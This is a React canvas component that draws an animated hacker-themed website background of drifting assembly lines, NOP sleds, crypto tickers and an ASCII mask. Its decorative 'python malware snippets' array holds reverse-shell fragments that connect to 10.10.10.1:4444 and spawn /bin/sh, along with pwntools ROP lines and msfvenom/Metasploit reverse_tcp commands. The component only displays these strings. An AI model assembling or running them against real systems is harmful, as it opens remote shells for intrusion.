'use client'

import { useEffect, useRef } from 'react'

// ─── macchiato colors ─────────────────────────────────────
const COLORS = [
  '#ed8796', // red
  '#f5a97f', // peach
  '#eed49f', // yellow
  '#a6da95', // green
  '#8bd5ca', // teal
  '#8aadf4', // blue
  '#c6a0f6', // mauve
  '#b7bdf8', // lavender
  '#91d7e3', // sky
  '#f0c6c6', // flamingo
  '#f4dbd6', // rosewater
]

// ─── disassembly lines ────────────────────────────────────
const ASM = [
  '0x08048f21  push   ebp',
  '0x08048f22  mov    ebp,esp',
  '0x08048f24  sub    esp,0x18',
  '0x08048f27  call   0x8048b30',
  '0x08048f2c  xor    eax,eax',
  '0x08048f2e  jmp    0x8048f40',
  '0x08048f30  cmp    [ebp-0x4],0x0',
  '0x08048f34  lea    eax,[ebp-0x8]',
  '0x08048f37  mov    [esp],eax',
  '0x08048f3a  ret',
  '0x08048f3b  nop',
  '0x08048f3c  pop    ebp',
  '0x08048f3e  jmp    eax',
  '0x08048f40  mov    eax,[ebp+0x8]',
  '0x08048f43  push   0xdeadbeef',
  '0x08048f48  call   system',
  '0x08048f4d  add    esp,0x4',
  '0x08048f50  test   eax,eax',
  '0x08048f52  jne    0x8048f21',
  '0xdeadbeef  int    0x80',
  '0x41414141  inc    ecx',
  '0x42424242  push   ebx',
  'ff d4       call   esp',
  'eb fe       jmp    $-0x2',
  'cd 80       int    0x80',
  '5c 90 90    pop    esp; nop',
]

// ─── NOP sleds ────────────────────────────────────────────
const NOPS = [
  '90 90 90 90 90 90 90 90 90 90 90 90 90 90 90 90',
  '90 90 90 90 90 90 90 90 90 90 90 90',
  '90 90 90 90 90 90 90 90',
  '\\x90\\x90\\x90\\x90\\x90\\x90\\x90\\x90\\x90\\x90\\x90\\x90',
  '\\x90\\x90\\x90\\x90\\x90\\x90\\x90\\x90\\x90\\x90\\x90\\x90\\x90\\x90\\x90\\x90\\x90\\x90\\x90\\x90\\x90\\x90',
  'nop; nop; nop; nop; nop; nop; nop; nop',
  '0x90, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90',
]

// ─── python malware snippets ──────────────────────────────
const PYTHON = [
  'import socket, subprocess, os',
  's = socket.socket()',
  's.connect(("10.10.10.1", 4444))',
  'os.dup2(s.fileno(), 0)',
  'subprocess.call(["/bin/sh"])',
  'shellcode = b"\\x31\\xc0\\x50\\x68"',
  'buf += b"\\x90" * 16',
  'payload = b"A" * 2003 + eip + nop + shell',
  'p.sendline(payload)',
  'r = remote("10.10.10.1", 4444)',
  'context.arch = "i386"',
  'elf = ELF("./vuln")',
  'libc = ELF("./libc.so.6")',
  'ret = rop.find_gadget(["ret"])[0]',
  'pop_rdi = rop.find_gadget(["pop rdi", "ret"])[0]',
  'p64(pop_rdi) + p64(next(libc.search(b"/bin/sh")))',
  'log.success(f"shell: {r.recvline()}")',
  'msf > use exploit/multi/handler',
  'msf > set LHOST 10.10.10.1',
  'msf > set PAYLOAD windows/shell_reverse_tcp',
  'msf > exploit',
  'msfvenom -p windows/shell_reverse_tcp',
  'LHOST=10.10.10.1 LPORT=4444 -f exe',
  '[*] Started reverse TCP handler',
  '[*] Sending stage...',
  '[*] Meterpreter session 1 opened',
  'meterpreter > shell',
  'C:\\Windows\\system32>whoami',
  'nt authority\\system',
]

// ─── crypto lines ─────────────────────────────────────────
const CRYPTO = [
  'BTC: $--,---',
  'ETH: $-,---',
  'XMR: $---',
  'SOL: $---',
  'BTC/USD ▲',
  'XMR ◆ privacy',
  '0x... transfer',
  'block: -------',
]

// ─── anon mask ASCII ──────────────────────────────────────
const ANON_MASK = [
  '  .---.',
  ' /     \\',
  '| o   o |',
  '|  \\_/  |',
  ' \\_____/',
  '  |   |',
  ' _|___|_',
]

// ─── all lines pool ───────────────────────────────────────
const ALL_LINES = [
  ...ASM,
  ...ASM, // double asm weight
  ...NOPS,
  ...PYTHON,
  ...CRYPTO,
]

interface FloatingLine {
  x: number
  y: number
  text: string
  color: string
  opacity: number
  size: number
  speed: number
}

interface NopSanta {
  x: number
  y: number
  speed: number
}

export default function BackgroundCanvas() {
  const canvasRef = useRef<HTMLCanvasElement>(null)

  useEffect(() => {
    const canvas = canvasRef.current
    if (!canvas) return
    const ctx = canvas.getContext('2d')
    if (!ctx) return

    let animId: number
    let w = window.innerWidth
    let h = window.innerHeight

    canvas.width = w
    canvas.height = h

    const resize = () => {
      w = window.innerWidth
      h = window.innerHeight
      canvas.width = w
      canvas.height = h
    }
    window.addEventListener('resize', resize)

    // ── generate floating lines ──
    const lines: FloatingLine[] = Array.from({ length: 120 }, () => ({
      x: Math.random() * w,
      y: Math.random() * h,
      text: ALL_LINES[Math.floor(Math.random() * ALL_LINES.length)],
      color: COLORS[Math.floor(Math.random() * COLORS.length)],
      opacity: 0.04 + Math.random() * 0.1,
      size: 7 + Math.random() * 3,
      speed: 0.1 + Math.random() * 0.3,
    }))

    // ── NOP sled santa ──
    const santa: NopSanta = { x: -400, y: h * 0.22, speed: 0.8 }

    // ── anon mask position (subtle, bottom right area) ──
    const anonX = w * 0.82
    const anonY = h * 0.65

    const draw = () => {
      ctx.clearRect(0, 0, w, h)

      // ── aurora orb background ──
      // dark base
      ctx.fillStyle = '#1e2030'
      ctx.fillRect(0, 0, w, h)

      // orb glow — radial gradient mimicking the aurora image
      const orbGrad = ctx.createRadialGradient(w * 0.5, h * 0.28, 0, w * 0.5, h * 0.28, w * 0.55)
      orbGrad.addColorStop(0,   'rgba(255,255,255,0.85)')
      orbGrad.addColorStop(0.15,'rgba(200,240,220,0.6)')
      orbGrad.addColorStop(0.28,'rgba(100,200,180,0.35)')
      orbGrad.addColorStop(0.4, 'rgba(30,120,100,0.2)')
      orbGrad.addColorStop(0.55,'rgba(20,60,80,0.1)')
      orbGrad.addColorStop(1,   'rgba(0,0,0,0)')
      ctx.fillStyle = orbGrad
      ctx.fillRect(0, 0, w, h)

      // side blue glow
      const leftGrad = ctx.createRadialGradient(0, h * 0.35, 0, 0, h * 0.35, w * 0.35)
      leftGrad.addColorStop(0,   'rgba(30,80,160,0.25)')
      leftGrad.addColorStop(1,   'rgba(0,0,0,0)')
      ctx.fillStyle = leftGrad
      ctx.fillRect(0, 0, w, h)

      const rightGrad = ctx.createRadialGradient(w, h * 0.35, 0, w, h * 0.35, w * 0.35)
      rightGrad.addColorStop(0,   'rgba(30,160,180,0.2)')
      rightGrad.addColorStop(1,   'rgba(0,0,0,0)')
      ctx.fillStyle = rightGrad
      ctx.fillRect(0, 0, w, h)

      // ── floating code lines ──
      lines.forEach(line => {
        ctx.font = `${line.size}px "JetBrains Mono", monospace`
        ctx.globalAlpha = line.opacity
        ctx.fillStyle = line.color
        ctx.fillText(line.text, line.x, line.y)

        // slow drift upward
        line.y -= line.speed
        if (line.y < -20) {
          line.y = h + 20
          line.x = Math.random() * w
          line.text = ALL_LINES[Math.floor(Math.random() * ALL_LINES.length)]
          line.color = COLORS[Math.floor(Math.random() * COLORS.length)]
        }
      })

      ctx.globalAlpha = 1

      // ── anon mask (subtle, fixed position) ──
      ctx.font = '11px "JetBrains Mono", monospace'
      ANON_MASK.forEach((line, i) => {
        ctx.globalAlpha = 0.06
        ctx.fillStyle = '#c6a0f6'
        ctx.fillText(line, anonX, anonY + i * 13)
      })
      ctx.globalAlpha = 1

      // ── NOP sled santa ──
      const nopText = `90 90 90 90 $4n7A 90 90 90 90`
      ctx.font = '10px "JetBrains Mono", monospace'
      ctx.globalAlpha = 0.18
      ctx.fillStyle = '#f4dbd6'
      ctx.fillText(nopText, santa.x, santa.y)
      ctx.globalAlpha = 1

      santa.x += santa.speed
      if (santa.x > w + 400) {
        santa.x = -400
        santa.y = h * 0.18 + Math.random() * h * 0.1
      }

      // ── "exploit" at bottom ──
      ctx.font = '11px "JetBrains Mono", monospace'
      ctx.globalAlpha = 0.08
      ctx.fillStyle = '#a6da95'
      ctx.fillText('msf6 exploit(multi/handler) > exploit', w * 0.05, h * 0.92)
      ctx.fillText('[*] exploit running...', w * 0.05, h * 0.94)
      ctx.globalAlpha = 1

      animId = requestAnimationFrame(draw)
    }

    draw()

    return () => {
      cancelAnimationFrame(animId)
      window.removeEventListener('resize', resize)
    }
  }, [])

  return (
    <canvas
      ref={canvasRef}
      style={{
        position: 'fixed',
        inset: 0,
        width: '100%',
        height: '100%',
        zIndex: 0,
        pointerEvents: 'none',
      }}
    />
  )
}
